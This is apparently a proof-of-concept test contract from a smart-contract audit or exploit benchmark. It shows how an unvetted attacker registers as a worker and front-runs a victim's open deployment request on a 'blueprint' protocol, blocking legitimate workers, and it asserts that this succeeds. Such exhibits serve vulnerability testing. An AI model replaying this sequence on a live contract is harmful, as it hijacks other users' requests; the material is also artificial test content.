// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9120_L10_r2 is ExhibitHarness {
    address internal victim = address(0x1234);
    address internal attacker = address(0xB0B);
    address internal worker1 = address(0x9999);
    address internal worker2 = address(0x8888);

    function exploit() internal override {
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // victim creates a request; a legit worker picks it up (normal flow works)
        bytes32 pid1 = keccak256("proj1");
        vm.prank(victim);
        bytes32 rid1 = blueprint.createProjectIDAndDeploymentRequest(pid1, "proposal", "url");
        vm.prank(worker1);
        blueprint.setWorkerPublicKey("worker1Key");
        vm.prank(worker1);
        bool okBefore = _probe(
            "pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, rid1)
        );
        assertTrue(okBefore, "legit pickup should succeed");

        // fresh request from the same victim
        bytes32 pid2 = keccak256("proj2");
        vm.prank(victim);
        bytes32 rid2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "proposal", "url");

        // attacker registers as worker (no vetting) and sweeps the open request
        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey("attackerKey");
        blueprint.submitDeploymentRequest(pid2, rid2);
        vm.stopPrank();

        // a different legitimate worker can no longer pick up the fresh request
        vm.prank(worker2);
        blueprint.setWorkerPublicKey("worker2Key");
        vm.prank(worker2);
        bool okAfter = _probe(
            "pickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, rid2)
        );
        assertFalse(okAfter, "pickup should be blocked by attacker sweep");
    }
}
